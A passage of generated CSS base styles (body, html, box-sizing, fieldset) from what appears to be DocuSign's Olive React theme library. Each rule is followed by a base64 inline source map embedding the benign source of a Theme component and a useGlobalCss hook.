cm92aWRlZFxuICAgKiBoZXJlIHdpbGwgYmUgbWVyZ2VkIHdpdGggdGhvc2UgcHJvdmlkZWQgYnkgYW5jZXN0b3IgVGhlbWUgY29tcG9uZW50c1xuICAgKiAod2l0aCB0aG9zZSBjbG9zZXN0IHRvIHRoZSBzdHlsZWQgY29tcG9uZW50IHRha2luZyBwcmVjZWRlbmNlKS5cbiAgICovXG4gIHN0eWxlczogUHJvcFR5cGVzLnNoYXBlKHt9KSxcblxuICB0b2tlbnM6IFByb3BUeXBlcy5zaGFwZSh7fSksXG59XG5cblRoZW1lLmRlZmF1bHRQcm9wcyA9IHtcbiAgYWNjb3VudEJyYW5kaW5nOiB1bmRlZmluZWQsXG4gIGNoaWxkcmVuOiB1bmRlZmluZWQsXG4gIGRvY3VTaWduVGhlbWU6IHVuZGVmaW5lZCxcbiAgZW5hYmxlR2xvYmFsQ3NzOiBmYWxzZSxcbiAgaWNvbnM6IHVuZGVmaW5lZCxcbiAgc3R5bGVzOiB1bmRlZmluZWQsXG4gIHRva2VuczogdW5kZWZpbmVkLFxufVxuXG5leHBvcnQgeyBUaGVtZUNvbnRleHQgfVxuXG5leHBvcnQgZGVmYXVsdCBUaGVtZVxuIl19 */


        body {
            background: #ffffff;
            color: #1e1e1e;
            font-family: "Helvetica Neue", HelveticaNeue, Helvetica, Arial,
                sans-serif;
        }

        /*# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi4uLy4uLy4uLy4uLy4uL3NyYy90aGVtaW5nL2NvbXBvbmVudHMvVGhlbWUvVGhlbWUuanMiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBeUQwQyIsImZpbGUiOiIuLi8uLi8uLi8uLi8uLi9zcmMvdGhlbWluZy9jb21wb25lbnRzL1RoZW1lL1RoZW1lLmpzIiwic291cmNlc0NvbnRlbnQiOlsiaW1wb3J0IFJlYWN0LCB7IHVzZUNvbnRleHQgfSBmcm9tICdyZWFjdCdcbmltcG9ydCBQcm9wVHlwZXMgZnJvbSAncHJvcC10eXBlcydcbmltcG9ydCB7IEdsb2JhbCwgY3NzIH0gZnJvbSAnQGVtb3Rpb24vY29yZSdcbmltcG9ydCB7IHVzZU1lbW9pemVkRGVlcG1lcmdlIH0gZnJvbSAnQGRzL3JlYWN0LXV0aWxzJ1xuXG5pbXBvcnQgT2xpdmVHbG9iYWxCYXNlQ3NzIGZyb20gJy4uLy4uL2RvY3VzaWduLXRoZW1lcy9vbGl2ZS9zdHlsZXMvR2xvYmFsQmFzZUNzcydcbmltcG9ydCBjb2JyYW5kaW5nIGZyb20gJy4uLy4uL2NvYnJhbmRpbmcnXG5cbmltcG9ydCB7IGNvbnNvbGVXYXJuIH0gZnJvbSAnLi4vLi4vLi4vbG9nZ2luZydcblxuY29uc3QgVGhlbWVDb250ZXh0ID0gUmVhY3QuY3JlYXRlQ29udGV4dCgpXG5cbmZ1bmN0aW9uIFRoZW1lKHByb3BzKSB7XG4gIGNvbnN0IHtcbiAgICBhY2NvdW50QnJhbmRpbmcsXG4gICAgY2hpbGRyZW4sXG4gICAgZG9jdVNpZ25UaGVtZSxcbiAgICBlbmFibGVHbG9iYWxDc3MsXG4gICAgaWNvbnMsXG4gICAgc3R5bGVzLFxuICAgIHRva2VucyxcbiAgfSA9IHByb3BzXG5cbiAgY29uc3QgdGhlbWVGcm9tQ29udGV4dCA9IHVzZUNvbnRleHQoVGhlbWVDb250ZXh0KSB8fCB7fVxuXG4gIGlmIChzdHlsZXMgfHwgaWNvbnMgfHwgdG9rZW5zKSB7XG4gICAgY29uc29sZVdhcm4oXG4gICAgICAnVGhlIFwic3R5bGVzXCIsIFwiaWNvbnNcIiwgYW5kIFwidG9rZW5zXCIgcHJvcHMgb2YgdGhlIFRoZW1lIGNvbXBvbmVudCBoYXZlIGJlZW4gZGVwcmVjYXRlZCwgYW5kIHdpbGwgYmUgcmVtb3ZlZCBpbiBhIGZ1dHVyZSByZWxlYXNlLiBJbnN0ZWFkIHVzZSB0aGUgXCJkb2N1U2lnblRoZW1lXCIgcHJvcCB3aXRoIGEgc3VwcG9ydGVkIERvY3VTaWduIHRoZW1lLidcbiAgICApXG4gIH1cblxuICAvKipcbiAgICogVE9ETzogRlJOVEVORC05NzIgLSBBZnRlciByZXF1aXJpbmcgYSB0aGVtZSwgd2Ugd2lsbCByZW1vdmUgaWNvbnMsIHN0eWxlcywgdG9rZW5zIHByb3BzLlxuICAgKiAgV2UgdGhlbiB3b24ndCBoYXZlIHRvIGNyZWF0ZSB0aGlzIFwidGhlbWVUb1VzZVwiIG9iamVjdFxuICAgKi9cbiAgY29uc3QgdGhlbWVUb1VzZSA9XG4gICAgZG9jdVNpZ25UaGVtZSB8fFxuICAgIChzdHlsZXMgJiYge1xuICAgICAgLi4uKGljb25zICYmIHsgaWNvbnMgfSksXG4gICAgICAvLyBlc2xpbnQtZGlzYWJsZS1uZXh0LWxpbmUgcmVhY3QvcHJvcC10eXBlc1xuICAgICAgLi4uKHN0eWxlcz8ubmFtZSAmJiB7IG5hbWU6IHN0eWxlcy5uYW1lIH0pLFxuICAgICAgLi4uKHN0eWxlcyAmJiB7IHN0eWxlcyB9KSxcbiAgICAgIC8vIGVzbGludC1kaXNhYmxlLW5leHQtbGluZSByZWFjdC9wcm9wLXR5cGVzXG4gICAgICAuLi4oKHRva2VucyB8fCBzdHlsZXM/LnRva2VucykgJiYgeyB0b2tlbnM6IHRva2VucyB8fCBzdHlsZXM/LnRva2VucyB9KSxcbiAgICB9KSB8fFxuICAgIHRoZW1lRnJvbUNvbnRleHRcblxuICBjb25zdCBtZXJnZWRUaGVtZSA9IHVzZU1lbW9pemVkRGVlcG1lcmdlKFxuICAgIHRoZW1lVG9Vc2UsXG4gICAgY29icmFuZGluZyhhY2NvdW50QnJhbmRpbmcpXG4gIClcblxuICBjb25zdCBnbG9iYWxCYXNlU3R5bGVzID1cbiAgICBtZXJnZWRUaGVtZT8uc3R5bGVzPy5HbG9iYWxCYXNlQ3NzIHx8IE9saXZlR2xvYmFsQmFzZUNzc1xuXG4gIHJldHVybiAoXG4gICAgPFRoZW1lQ29udGV4dC5Qcm92aWRlciB2YWx1ZT17bWVyZ2VkVGhlbWV9PlxuICAgICAge2VuYWJsZUdsb2JhbENzcyAmJiA8R2xvYmFsIHN0eWxlcz17Y3NzKGdsb2JhbEJhc2VTdHlsZXMpfSAvPn1cbiAgICAgIHtjaGlsZHJlbn1cbiAgICA8L1RoZW1lQ29udGV4dC5Qcm92aWRlcj5cbiAgKVxufVxuXG5UaGVtZS5wcm9wVHlwZXMgPSB7XG4gIC8qKlxuICAgKiBBbiBBY2NvdW50QnJhbmRpbmcgb2JqZWN0IHRoYXQgcHJvdmlkZXMgYSBzdHJpbmcgd2l0aCBhIGhleCBjb2xvciB2YWx1ZVxuICAgKiAoZS5nLiAnI0ZGMDBGRicpIGZvciB0aGUgZm9sbG93aW5nIGtleXM6XG4gICAqXG4gICAqIC0gYnV0dG9uTWFpbkJhY2tncm91bmRcbiAgICogLSBidXR0b25NYWluVGV4dFxuICAgKiAtIGJ1dHRvblByaW1hcnlCYWNrZ3JvdW5kXG4gICAqIC0gYnV0dG9uUHJpbWFyeVRleHRcbiAgICogLSBoZWFkZXJCYWNrZ3JvdW5kXG4gICAqIC0gaGVhZGVyVGV4dFxuICAgKlxuICAgKiBUaGUgcHJvdmlkZWQgY29sb3JzIHdpbGwgYmUgdXNlZCB0byBhcHBseSBjdXN0b20gc3R5bGVzIHRvIGVsaWdpYmxlIGNvbXBvbmVudHMsXG4gICAqIGFuZCB3aWxsIHRha2UgcHJpb3JpdHkgb3ZlciBhbnkgb3RoZXIgc3R5bGVzIHByb3ZpZGVkIChkZWZhdWx0IG9yIG90aGVyd2lzZSxcbiAgICogaW5jbHVkaW5nIGFueSBwcm92aWRlZCB0byB0aGUgJ3N0eWxlcycgcHJvcCBvZiB0aGlzIGNvbXBvbmVudCkuXG4gICAqXG4gICAqIEluIHRoZSBjYXNlIG9mIG5lc3RlZCBpbnN0YW5jZXMgb2YgdGhlIFRoZW1lIGNvbXBvbmVudCwgc3R5bGVzIGdlbmVyYXRlZFxuICAgKiBoZXJlIGZyb20gdGhlIHByb3ZpZGVkIEFjY291bnRCcmFuZGluZyBvYmplY3Qgd2lsbCBiZSBtZXJnZWQgd2l0aCB0aG9zZSBnZW5lcmF0ZWRcbiAgICogYnkgYW5jZXN0b3IgVGhlbWUgY29tcG9uZW50cyAod2l0aCB0aG9zZSBjbG9zZXN0IHRvIHRoZSBzdHlsZWQgY29tcG9uZW50XG4gICAqIHRha2luZyBwcmVjZWRlbmNlKSwgd2l0aCB0aGUgcmVzdWx0aW5nIHN0eWxlcyB0YWtpbmcgcHJpb3JpdHkgb3ZlciBhbnkgb3RoZXJcbiAgICogc3R5bGVzIHByb3ZpZGVkIChhcyBkZXRhaWxlZCBhYm92ZSkuXG4gICAqL1xuICBhY2NvdW50QnJhbmRpbmc6IFByb3BUeXBlcy5zaGFwZSh7fSksXG5cbiAgLyoqXG4gICAqIFRoZSBjb250ZW50IHRvIGJlIGRpc3BsYXllZCBhbmQgdG8gcmVjZWl2ZSB0aGUgc3R5bGVzIGFuZCBpY29ucyBwcm92aWRlZFxuICAgKiBieSB0aGlzIGNvbXBvbmVudCAoZm9yIHRob3NlIGVsaWdpYmxlIGNvbXBvbmVudHMpLlxuICAgKi9cbiAgY2hpbGRyZW46IFByb3BUeXBlcy5ub2RlLFxuXG4gIC8qKlxuICAgKiBXaGljaCBEb2N1U2lnbiB0aGVtZSB0byB1c2UuIEN1cnJlbnRseSBzdXBwb3J0cyBPbGl2ZSBhbmQgSW5rIHRoZW1lcy5cbiAgICogWW91IGNhbiBpbXBvcnQgdGhlc2UgZGlyZWN0bHkgZnJvbSBAb2xpdmUvcmVhY3QuXG4gICAqIGltcG9ydCB7IElua0RvY3VTaWduVGhlbWUsIE9saXZlRG9jdVNpZ25UaGVtZSB9IGZyb20gJ0BvbGl2ZS9yZWFjdCdcbiAgICovXG4gIGRvY3VTaWduVGhlbWU6IFByb3BUeXBlcy5zaGFwZSh7fSksXG5cbiAgLyoqXG4gICAqIEluamVjdCBnbG9iYWwgc3R5bGVzIGZvciB0aGUgcHJvdmlkZWQgdGhlbS5cbiAgICovXG4gIGVuYWJsZUdsb2JhbENzczogUHJvcFR5cGVzLmJvb2wsXG5cbiAgLyoqXG4gICAqIFRoZSBzZXQgb2YgaWNvbnMgdG8gYmUgdXNlZCBieSBlbGlnaWJsZSBkZXNjZW5kYW50IGNvbXBvbmVudHMuXG4gICAqXG4gICAqIFRoZSBwcm92aWRlZCB2YWx1ZSBzaG91bGQgYmUgYW4gb2JqZWN0IHdpdGggdGhlIHNoYXBlOlxuICAgKlxuICAgKiB7XG4gICAqICAgZGVmYXVsdFNpemU6IG51bWJlciwgIC8vIHRoZSBkZWZhdWx0IHNpemUgb2YgdGhlIGljb25zIGluIHRoZSBzZXQsIGluIHB4IHVuaXRzXG4gICAqICAgc3ZnSWNvbnM6IHsgaWNvbk5hbWU6IHN2Z1N0cmluZyB9XG4gICAqIH1cbiAgICpcbiAgICogTm90ZSB0aGF0LCB1bmxpa2Ugc3R5bGVzLCB0aGUgaWNvbnMgcHJvdmlkZWQgaGVyZSB3aWxsIHJlcGxhY2UgKG5vdCBtZXJnZSB3aXRoKVxuICAgKiBhbnkgaWNvbnMgcHJvdmlkZWQgYnkgYW4gYW5jZXN0b3IgVGhlbWUgY29tcG9uZW50LiBUaGF0IGlzLCB0aGUgYXZhaWxhYmxlIGljb25zXG4gICAqICh3aXRoIHRoZWlyIHJlc3BlY3RpdmUgZGVmYXVsdCBzaXplcykgd2lsbCBhbHdheXMgYmU6XG4gICAqXG4gICAqIDEuIHRoZSBkZWZhdWx0IHNldCBwcm92aWRlZCBieSB0aGUgT2xpdmVSZWFjdCBsaWJyYXJ5XG4gICAqIC0gcGx1cyAtXG4gICAqIDIuIHRoZSBzZXQgcHJvdmlkZWQgYnkgdGhlIG5lYXJlc3QgYW5jZXN0b3IgVGhlbWUgY29tcG9uZW50IChhbnkgaWNvbnNcbiAgICogaW4gdGhpcyBzZXQgdGhhdCBzaGFyZSBhIG5hbWUgd2l0aCB0aGUgZGVmYXVsdCBpY29ucyBwcm92aWRlZCBieSBPbGl2ZVJlYWN0XG4gICAqIHdpbGwgdGFrZSBwcmVjZWRlbmNlIHdoZW4gdXNlZClcbiAgICovXG4gIGljb25zOiBQcm9wVHlwZXMuc2hhcGUoe30pLFxuXG4gIC8qKlxuICAgKiBBbiBvYmplY3QgdGhhdCBjb2xsZWN0cyB0aGUgc3R5bGVzIHRvIGJlIGFwcGxpZWQgdG8gY29tcG9uZW50cyBhbmQgdGhlaXJcbiAgICogc3ViLWNvbXBvbmVudHMsIGFzc2lnbmluZyB0aG9zZSBzdHlsZXMgdG8gYSBrZXkgbmFtZWQgZm9yIHRoZSBmYW1pbHkgb2ZcbiAgICogY29tcG9uZW50cyB0aGF0IHRoZXkgYWZmZWN0LCBlLmcuOlxuICAgKlxuICAgKiB7XG4gICAqICAgQnV0dG9uOiB7IC4uLiB9LCAgLy8gc3R5bGVzIHRvIGFwcGx5IHRvIHRoZSBCdXR0b24gZmFtaWx5IG9mIGNvbXBvbmVudHNcbiAgICogICBIZWFkZXI6IHsgLi4uIH0sICAvLyBzdHlsZXMgdG8gYXBwbHkgdG8gdGhlIEhlYWRlciBmYW1pbHkgb2YgY29tcG9uZW50c1xuICAgKiAgIE1lbnU6IHsgLi4uIH0sICAvLyBzdHlsZXMgdG8gYXBwbHkgdG8gdGhlIE1lbnUgZmFtaWx5IG9mIGNvbXBvbmVudHNcbiAgICogICAuLi5cbiAgICogfVxuICAgKlxuICAgKiBJbiB0aGUgY2FzZSBvZiBuZXN0ZWQgaW5zdGFuY2VzIG9mIHRoZSBUaGVtZSBjb21wb25lbnQsIHN0eWxlcyBwcm92aWRlZFxuICAgKiBoZXJlIHdpbGwgYmUgbWVyZ2VkIHdpdGggdGhvc2UgcHJvdmlkZWQgYnkgYW5jZXN0b3IgVGhlbWUgY29tcG9uZW50c1xuICAgKiAod2l0aCB0aG9zZSBjbG9zZXN0IHRvIHRoZSBzdHlsZWQgY29tcG9uZW50IHRha2luZyBwcmVjZWRlbmNlKS5cbiAgICovXG4gIHN0eWxlczogUHJvcFR5cGVzLnNoYXBlKHt9KSxcblxuICB0b2tlbnM6IFByb3BUeXBlcy5zaGFwZSh7fSksXG59XG5cblRoZW1lLmRlZmF1bHRQcm9wcyA9IHtcbiAgYWNjb3VudEJyYW5kaW5nOiB1bmRlZmluZWQsXG4gIGNoaWxkcmVuOiB1bmRlZmluZWQsXG4gIGRvY3VTaWduVGhlbWU6IHVuZGVmaW5lZCxcbiAgZW5hYmxlR2xvYmFsQ3NzOiBmYWxzZSxcbiAgaWNvbnM6IHVuZGVmaW5lZCxcbiAgc3R5bGVzOiB1bmRlZmluZWQsXG4gIHRva2VuczogdW5kZWZpbmVkLFxufVxuXG5leHBvcnQgeyBUaGVtZUNvbnRleHQgfVxuXG5leHBvcnQgZGVmYXVsdCBUaGVtZVxuIl19 */


        html {
            box-sizing: border-box;
            -webkit-text-size-adjust: 100%;
            text-size-adjust: 100%;
        }

        /*# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi4uLy4uLy4uLy4uL3NyYy9pbnRlcm5hbC9ob29rcy91c2VHbG9iYWxDc3MuanMiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBMEJzQyIsImZpbGUiOiIuLi8uLi8uLi8uLi9zcmMvaW50ZXJuYWwvaG9va3MvdXNlR2xvYmFsQ3NzLmpzIiwic291cmNlc0NvbnRlbnQiOlsiaW1wb3J0IFJlYWN0LCB7IHVzZUVmZmVjdCwgdXNlUmVmIH0gZnJvbSAncmVhY3QnXG5cbmltcG9ydCBSZWFjdERPTSBmcm9tICdyZWFjdC1kb20nXG5pbXBvcnQgeyBHbG9iYWwsIGNzcyB9IGZyb20gJ0BlbW90aW9uL2NvcmUnXG5pbXBvcnQgeyBkb2N1bWVudCB9IGZyb20gJy4uLy4uL3N1cHBvcnQvV2ViQVBJJ1xuXG4vKipcbiAqIEEgY3VzdG9tIFJlYWN0IGhvb2sgdGhhdCBpbnNlcnRzIENTUyBpbnRvIHRoZSBET00sIHVzZWZ1bCBmb3IgYWRkaW5nXG4gKiBDU1MgcmVzZXRzIC8gbm9ybWFsaXphdGlvbiAvIGJhc2Ugc3R5bGVzLlxuICpcbiAqIFdoZW4gdGhlIGNvbXBvbmVudCB1c2luZyB0aGlzIGhvb2sgaXMgdW5tb3VudGVkLCB0aGUgQ1NTIHRoYXQgd2FzIGluc2VydGVkXG4gKiBpcyByZW1vdmVkIGFzIHBhcnQgb2YgaXRzIGNsZWFudXAuXG4gKlxuICogQHBhcmFtIHtzdHJpbmd9IGdsb2JhbENzcyAtIEEgc3RyaW5nIGNvbnRhaW5pbmcgQ1NTIHJ1bGVzIHRvIGJlIGluc2VydGVkIGludG8gdGhlIERPTS5cbiAqIEBwYXJhbSB7Ym9vbGVhbn0gW3VzZVJ1bGVzPXRydWVdIC0gQSBib29sZWFuIHNwZWNpZnlpbmcgd2hldGhlciBvciBub3QgdGhlIHByb3ZpZGVkIHN0eWxlc1xuICogc2hvdWxkIGJlIGluc2VydGVkLiBOT1RFOiBSZWFjdCBob29rcyBjYW5ub3QgYmUgY29uZGl0aW9uYWxseSBleGVjdXRlZCwgc28gdGhpcyBib29sZWFuXG4gKiBpcyBwcm92aWRlZCBhcyBhIG1lYW5zIG9mIGR5bmFtaWNhbGx5IHVwZGF0aW5nIHdoZXRoZXIgb3Igbm90IHRoZSBwcm92aWRlZCBDU1MgcnVsZXNcbiAqIHNob3VsZCBiZSB1c2VkLlxuICovXG5jb25zdCB1c2VHbG9iYWxDc3MgPSAoZ2xvYmFsQ3NzLCB1c2VSdWxlcyA9IHRydWUpID0+IHtcbiAgY29uc3QgR2xvYmFsQ3NzRWxlbWVudCA9IHVzZVJlZihkb2N1bWVudC5jcmVhdGVFbGVtZW50KCdkaXYnKSlcblxuICB1c2VFZmZlY3QoKCkgPT4ge1xuICAgIGNvbnN0IHJlbmRlclRhcmdldCA9IEdsb2JhbENzc0VsZW1lbnQuY3VycmVudFxuXG4gICAgaWYgKHVzZVJ1bGVzKSB7XG4gICAgICBSZWFjdERPTS5yZW5kZXIoPEdsb2JhbCBzdHlsZXM9e2NzcyhnbG9iYWxDc3MpfSAvPiwgcmVuZGVyVGFyZ2V0KVxuXG4gICAgICByZXR1cm4gKCkgPT4gUmVhY3RET00udW5tb3VudENvbXBvbmVudEF0Tm9kZShyZW5kZXJUYXJnZXQpXG4gICAgfVxuXG4gICAgcmV0dXJuICgpID0+IHt9XG4gIH0sIFtnbG9iYWxDc3MsIHVzZVJ1bGVzXSlcbn1cblxuZXhwb3J0IGRlZmF1bHQgdXNlR2xvYmFsQ3NzXG4iXX0= */


        body {
            -webkit-font-smoothing: antialiased;
            -moz-osx-font-smoothing: grayscale;
            font-weight: normal;
            margin: 0;
            text-rendering: optimizeLegibility;
        }

        /*# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi4uLy4uLy4uLy4uL3NyYy9pbnRlcm5hbC9ob29rcy91c2VHbG9iYWxDc3MuanMiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBMEJzQyIsImZpbGUiOiIuLi8uLi8uLi8uLi9zcmMvaW50ZXJuYWwvaG9va3MvdXNlR2xvYmFsQ3NzLmpzIiwic291cmNlc0NvbnRlbnQiOlsiaW1wb3J0IFJlYWN0LCB7IHVzZUVmZmVjdCwgdXNlUmVmIH0gZnJvbSAncmVhY3QnXG5cbmltcG9ydCBSZWFjdERPTSBmcm9tICdyZWFjdC1kb20nXG5pbXBvcnQgeyBHbG9iYWwsIGNzcyB9IGZyb20gJ0BlbW90aW9uL2NvcmUnXG5pbXBvcnQgeyBkb2N1bWVudCB9IGZyb20gJy4uLy4uL3N1cHBvcnQvV2ViQVBJJ1xuXG4vKipcbiAqIEEgY3VzdG9tIFJlYWN0IGhvb2sgdGhhdCBpbnNlcnRzIENTUyBpbnRvIHRoZSBET00sIHVzZWZ1bCBmb3IgYWRkaW5nXG4gKiBDU1MgcmVzZXRzIC8gbm9ybWFsaXphdGlvbiAvIGJhc2Ugc3R5bGVzLlxuICpcbiAqIFdoZW4gdGhlIGNvbXBvbmVudCB1c2luZyB0aGlzIGhvb2sgaXMgdW5tb3VudGVkLCB0aGUgQ1NTIHRoYXQgd2FzIGluc2VydGVkXG4gKiBpcyByZW1vdmVkIGFzIHBhcnQgb2YgaXRzIGNsZWFudXAuXG4gKlxuICogQHBhcmFtIHtzdHJpbmd9IGdsb2JhbENzcyAtIEEgc3RyaW5nIGNvbnRhaW5pbmcgQ1NTIHJ1bGVzIHRvIGJlIGluc2VydGVkIGludG8gdGhlIERPTS5cbiAqIEBwYXJhbSB7Ym9vbGVhbn0gW3VzZVJ1bGVzPXRydWVdIC0gQSBib29sZWFuIHNwZWNpZnlpbmcgd2hldGhlciBvciBub3QgdGhlIHByb3ZpZGVkIHN0eWxlc1xuICogc2hvdWxkIGJlIGluc2VydGVkLiBOT1RFOiBSZWFjdCBob29rcyBjYW5ub3QgYmUgY29uZGl0aW9uYWxseSBleGVjdXRlZCwgc28gdGhpcyBib29sZWFuXG4gKiBpcyBwcm92aWRlZCBhcyBhIG1lYW5zIG9mIGR5bmFtaWNhbGx5IHVwZGF0aW5nIHdoZXRoZXIgb3Igbm90IHRoZSBwcm92aWRlZCBDU1MgcnVsZXNcbiAqIHNob3VsZCBiZSB1c2VkLlxuICovXG5jb25zdCB1c2VHbG9iYWxDc3MgPSAoZ2xvYmFsQ3NzLCB1c2VSdWxlcyA9IHRydWUpID0+IHtcbiAgY29uc3QgR2xvYmFsQ3NzRWxlbWVudCA9IHVzZVJlZihkb2N1bWVudC5jcmVhdGVFbGVtZW50KCdkaXYnKSlcblxuICB1c2VFZmZlY3QoKCkgPT4ge1xuICAgIGNvbnN0IHJlbmRlclRhcmdldCA9IEdsb2JhbENzc0VsZW1lbnQuY3VycmVudFxuXG4gICAgaWYgKHVzZVJ1bGVzKSB7XG4gICAgICBSZWFjdERPTS5yZW5kZXIoPEdsb2JhbCBzdHlsZXM9e2NzcyhnbG9iYWxDc3MpfSAvPiwgcmVuZGVyVGFyZ2V0KVxuXG4gICAgICByZXR1cm4gKCkgPT4gUmVhY3RET00udW5tb3VudENvbXBvbmVudEF0Tm9kZShyZW5kZXJUYXJnZXQpXG4gICAgfVxuXG4gICAgcmV0dXJuICgpID0+IHt9XG4gIH0sIFtnbG9iYWxDc3MsIHVzZVJ1bGVzXSlcbn1cblxuZXhwb3J0IGRlZmF1bHQgdXNlR2xvYmFsQ3NzXG4iXX0= */


        *,
        ::after,
        ::before {
            box-sizing: inherit;
        }

        /*# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi4uLy4uLy4uLy4uL3NyYy9pbnRlcm5hbC9ob29rcy91c2VHbG9iYWxDc3MuanMiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBMEJzQyIsImZpbGUiOiIuLi8uLi8uLi8uLi9zcmMvaW50ZXJuYWwvaG9va3MvdXNlR2xvYmFsQ3NzLmpzIiwic291cmNlc0NvbnRlbnQiOlsiaW1wb3J0IFJlYWN0LCB7IHVzZUVmZmVjdCwgdXNlUmVmIH0gZnJvbSAncmVhY3QnXG5cbmltcG9ydCBSZWFjdERPTSBmcm9tICdyZWFjdC1kb20nXG5pbXBvcnQgeyBHbG9iYWwsIGNzcyB9IGZyb20gJ0BlbW90aW9uL2NvcmUnXG5pbXBvcnQgeyBkb2N1bWVudCB9IGZyb20gJy4uLy4uL3N1cHBvcnQvV2ViQVBJJ1xuXG4vKipcbiAqIEEgY3VzdG9tIFJlYWN0IGhvb2sgdGhhdCBpbnNlcnRzIENTUyBpbnRvIHRoZSBET00sIHVzZWZ1bCBmb3IgYWRkaW5nXG4gKiBDU1MgcmVzZXRzIC8gbm9ybWFsaXphdGlvbiAvIGJhc2Ugc3R5bGVzLlxuICpcbiAqIFdoZW4gdGhlIGNvbXBvbmVudCB1c2luZyB0aGlzIGhvb2sgaXMgdW5tb3VudGVkLCB0aGUgQ1NTIHRoYXQgd2FzIGluc2VydGVkXG4gKiBpcyByZW1vdmVkIGFzIHBhcnQgb2YgaXRzIGNsZWFudXAuXG4gKlxuICogQHBhcmFtIHtzdHJpbmd9IGdsb2JhbENzcyAtIEEgc3RyaW5nIGNvbnRhaW5pbmcgQ1NTIHJ1bGVzIHRvIGJlIGluc2VydGVkIGludG8gdGhlIERPTS5cbiAqIEBwYXJhbSB7Ym9vbGVhbn0gW3VzZVJ1bGVzPXRydWVdIC0gQSBib29sZWFuIHNwZWNpZnlpbmcgd2hldGhlciBvciBub3QgdGhlIHByb3ZpZGVkIHN0eWxlc1xuICogc2hvdWxkIGJlIGluc2VydGVkLiBOT1RFOiBSZWFjdCBob29rcyBjYW5ub3QgYmUgY29uZGl0aW9uYWxseSBleGVjdXRlZCwgc28gdGhpcyBib29sZWFuXG4gKiBpcyBwcm92aWRlZCBhcyBhIG1lYW5zIG9mIGR5bmFtaWNhbGx5IHVwZGF0aW5nIHdoZXRoZXIgb3Igbm90IHRoZSBwcm92aWRlZCBDU1MgcnVsZXNcbiAqIHNob3VsZCBiZSB1c2VkLlxuICovXG5jb25zdCB1c2VHbG9iYWxDc3MgPSAoZ2xvYmFsQ3NzLCB1c2VSdWxlcyA9IHRydWUpID0+IHtcbiAgY29uc3QgR2xvYmFsQ3NzRWxlbWVudCA9IHVzZVJlZihkb2N1bWVudC5jcmVhdGVFbGVtZW50KCdkaXYnKSlcblxuICB1c2VFZmZlY3QoKCkgPT4ge1xuICAgIGNvbnN0IHJlbmRlclRhcmdldCA9IEdsb2JhbENzc0VsZW1lbnQuY3VycmVudFxuXG4gICAgaWYgKHVzZVJ1bGVzKSB7XG4gICAgICBSZWFjdERPTS5yZW5kZXIoPEdsb2JhbCBzdHlsZXM9e2NzcyhnbG9iYWxDc3MpfSAvPiwgcmVuZGVyVGFyZ2V0KVxuXG4gICAgICByZXR1cm4gKCkgPT4gUmVhY3RET00udW5tb3VudENvbXBvbmVudEF0Tm9kZShyZW5kZXJUYXJnZXQpXG4gICAgfVxuXG4gICAgcmV0dXJuICgpID0+IHt9XG4gIH0sIFtnbG9iYWxDc3MsIHVzZVJ1bGVzXSlcbn1cblxuZXhwb3J0IGRlZmF1bHQgdXNlR2xvYmFsQ3NzXG4iXX0= */


        fieldset {
            border: 0;
            margin: 0;
            min-width: 0;
            padding: 0.01em 0 0 0;
        }

        /*# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi4uLy4uLy4uLy4uL3NyYy9pbnRlcm5hbC9ob29rcy91c2VHbG9iYWxDc3MuanMiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBMEJzQyIsImZpbGUiOiIuLi8uLi8uLi8uLi9zcmMvaW50ZXJuYWwvaG9va3MvdXNlR2xvYmFsQ3NzLmpzIiwic291cmNlc0NvbnRlbnQiOlsiaW1wb3J0IFJlYWN0LCB7IHVzZUVmZmVjdCwgdXNlUmVmIH0gZnJvbSAncmVhY3QnXG5cbmltcG9ydCBSZWFjdERPTSBmcm9tICdyZWFjdC1kb20nXG5pbXBvcnQgeyBHbG9iYWwsIGNzcyB9IGZyb20gJ0BlbW90aW9uL2NvcmUnXG5pbXBvcnQgeyBkb2N1bWVudCB9IGZyb20gJy4uLy4uL3N1cHBvcnQvV2ViQVBJJ1xuXG4vKipcbiAqIEEgY3VzdG9tIFJlYWN0IGhvb2sgdGhhdCBpbnNlcnRzIENTUyBpbnRvIHRoZSBET00sIHVzZWZ1bCBmb3IgYWRkaW5nXG4gKiBDU1MgcmVzZXRzIC8gbm9ybWFsaXphdGlvbiAvIGJhc2Ugc3R5bGVzLlxuICpcbiAqIFdoZW4gdGhlIGNvbXBvbmVudCB1c2luZyB0aGlzIGhvb2sgaXMgdW5tb3VudGVkLCB0aGUgQ1NTIHRoYXQgd2FzIGluc2VydGVkXG4gKiBpcyByZW1vdmVkIGFzIHBhcnQgb2YgaXRzIGNsZWFudXAuXG4gKlxuICogQHBhcmFtIHtzdHJpbmd9IGdsb2JhbENzcyAtIEEgc3RyaW5nIGNvbnRhaW5pbmcgQ1NTIHJ1bGVzIHRvIGJlIGluc2VydGVkIGludG8gdGhlIERPTS5cbiAqIEBwYXJhbSB7Ym9vbGVhbn0gW3VzZVJ1bGVzPXRydWVdIC0gQSBib29sZWFuIHNwZWNpZnlpbmcgd2hldGhlciBvciBub3QgdGhlIHByb3ZpZGVkIHN0eWxlc1xuICogc2hvdWxkIGJlIGluc2VydGVkLiBOT1RFOiBSZWFjdCBob29rcyBjYW5ub3QgYmUgY29uZGl0aW9uYWxseSBleGVjdXRlZCwgc28gdGhpcyBib29sZWFuXG4gKiBpcyBwcm92aWRlZCBhcyBhIG1lYW5zIG9mIGR5bmFtaWNhbGx5IHVwZGF0aW5nIHdoZXRoZXIgb3Igbm90IHRoZSBwcm92aWRlZCBDU1MgcnVsZXNcbiAqIHNob3VsZCBiZSB1c2VkLlxuICovXG5jb25zdCB1c2VHbG9iYWxDc3MgPSAoZ2xvYmFsQ3NzLCB1c2VSdWxlcyA9IHRydWUpID0+IHtcbiAgY29uc3QgR2xvYmFsQ3NzRW